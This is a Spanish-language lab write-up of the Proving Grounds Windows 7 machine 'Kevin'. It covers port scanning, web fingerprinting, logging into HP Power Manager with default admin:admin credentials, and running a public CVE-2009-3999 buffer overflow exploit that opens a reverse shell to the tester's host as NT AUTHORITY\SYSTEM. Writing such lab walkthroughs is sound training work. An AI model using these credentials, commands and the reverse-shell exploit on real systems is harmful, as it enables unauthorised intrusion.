---
icon: windows
---

# Kevin

### Resumen

#### Detalles

| Campo                 | Detalle         |
| --------------------- | --------------- |
| **Nombre**            | Kevin           |
| **Sistema Operativo** | Windows         |
| **Plataforma**        | Proving Grounds |
| **Fecha**             | 09/12/2026      |
| **IP Objetivo**       | 192.168.104.45  |

#### Executive Summary

La máquina **Kevin** es un equipo **Windows 7 Ultimate** que se comprometió por completo a través de su interfaz web de gestión de SAI. En el puerto 80 se encontró **HP Power Manager**, servido por **GoAhead WebServer**, que aceptaba las credenciales por defecto `admin:admin` y reveló en su página "About" la versión **4.2 (Build 7)**.

Esa versión es vulnerable a un **Buffer Overflow** remoto (**CVE-2009-3999**). Como el servicio se ejecutaba con los máximos privilegios del sistema, el exploit devolvió directamente una reverse shell como **NT AUTHORITY\SYSTEM**, sin necesidad de escalada posterior.

**Impacto:** compromiso total del servidor como SYSTEM, debido al uso de credenciales por defecto, una versión obsoleta y vulnerable de HP Power Manager y su ejecución con privilegios máximos.

#### Técnicas

* Default Credentials (admin:admin)
* Buffer Overflow (CVE-2009-3999)

### Information Gathering

#### Port Scanning

##### TCP

Port discovering y detección de servicios y versiones

```bash
sudo nmap -sSVC -Pn -n --min-rate 5000 -p- -vv 192.168.104.45
```

| Puerto     | Servicio   | Versión                                                       |
| ---------- | ---------- | ------------------------------------------------------------- |
| 80/tcp     | http       | GoAhead WebServer                                             |
| 135/tcp    | msrpc      | Microsoft Windows RPC                                         |
| 139/tcp    | netbios    | Microsoft Windows netbios-ssn                                 |
| 445/tcp    | smb        | Windows 7 Ultimate N 7600 microsoft-ds (workgroup: WORKGROUP) |
| 3389/tcp   | rdp        |                                                               |
| 3573/tcp   | tag-ups-1? |                                                               |
| 49152+/tcp | msrpc      | Microsoft Windows RPC                                         |

El banner de SMB identifica la máquina como un **Windows 7 Ultimate N** (build 7600) fuera de dominio.

#### Enumeration

##### Web

Identificación de las tecnologías de la web

```bash
whatweb -a 3 http://192.168.104.45
```

```
http://192.168.104.45 [302 Found] GoAhead-Webs, HTTPServer[GoAhead-Webs], RedirectLocation[http://192.168.104.45/index.asp]
http://192.168.104.45/index.asp [200 OK] GoAhead-Webs, PasswordField[Password], Title[HP Power Manager]
```

* La web es el panel de **HP Power Manager**, una consola web para gestionar SAI de HP, servida por **GoAhead WebServer** (servidor web embebido)
* Las credenciales por defecto `admin:admin` eran válidas en el login

<figure><img src="../../../.gitbook/assets/Panel de HP Power Manager tras autenticarse con adminadmin.png" alt="Panel de HP Power Manager tras autenticarse con admin:admin"><figcaption><p>Panel de HP Power Manager tras autenticarse con admin:admin</p></figcaption></figure>

* La página "About" del panel reveló la versión **HP Power Manager 4.2 (Build 7)**

<figure><img src="../../../.gitbook/assets/Versión 4.2 (Build 7) en la página About de HP Power Manager.png" alt="Versión 4.2 (Build 7) en la página About de HP Power Manager"><figcaption><p>Versión 4.2 (Build 7) en la página About de HP Power Manager</p></figcaption></figure>

Búsqueda de exploits públicos para el software identificado

```bash
searchsploit "HP Power Manager"
```

<figure><img src="../../../.gitbook/assets/Resultados de searchsploit para HP Power Manager.png" alt="Resultados de searchsploit para HP Power Manager"><figcaption><p>Resultados de searchsploit para HP Power Manager</p></figcaption></figure>

**Resultado:** La versión es vulnerable a un **Buffer Overflow** remoto (CVE-2009-3999).

### Explotación

#### Foothold

* **Vulnerabilidad:** Buffer Overflow (CVE-2009-3999) en HP Power Manager 4.2 (Build 7)
* **Exploit:** <a href="https://github.com/AC8999/CVE-2009-3999-HP-Power-Manager-4.2-Build-7-Buffer-Overflow" target="_blank">https://github.com/AC8999/CVE-2009-3999-HP-Power-Manager-4.2-Build-7-Buffer-Overflow</a>
* **Procedimiento:**

1. **Se lanza el exploit del Buffer Overflow**: el script genera con `msfvenom` un payload de reverse shell para Windows x86, lo envía al puerto 80 y deja un listener a la escucha en el puerto 9401.

```bash
python3 CVE-2009-3999.py 192.168.104.45 80 192.168.45.168 9401
```

```
[+] Sending exploit to 192.168.104.45:80
[+] Exploit sent. Starting listener on 9401...
Connection received on 192.168.104.45 49222

C:\Windows\system32>whoami
nt authority\system
```

<figure><img src="../../../.gitbook/assets/Ejecución del exploit y reverse shell como nt authority-system.png" alt="Ejecución del exploit y reverse shell como nt authority\system"><figcaption><p>Ejecución del exploit y reverse shell como nt authority\system</p></figcaption></figure>

Se obtuvo una shell como: `nt authority\system`

* **Evidencia:** (`proof.txt`)

<figure><img src="../../../.gitbook/assets/Lectura de proof.txt en el escritorio de Administrator.png" alt="Lectura de proof.txt en el escritorio de Administrator"><figcaption><p>Lectura de proof.txt en el escritorio de Administrator</p></figcaption></figure>

#### Privesc

No fue necesaria: el servicio de HP Power Manager se ejecutaba como `NT AUTHORITY\SYSTEM`, así que el Foothold ya otorgó el máximo nivel de privilegios.
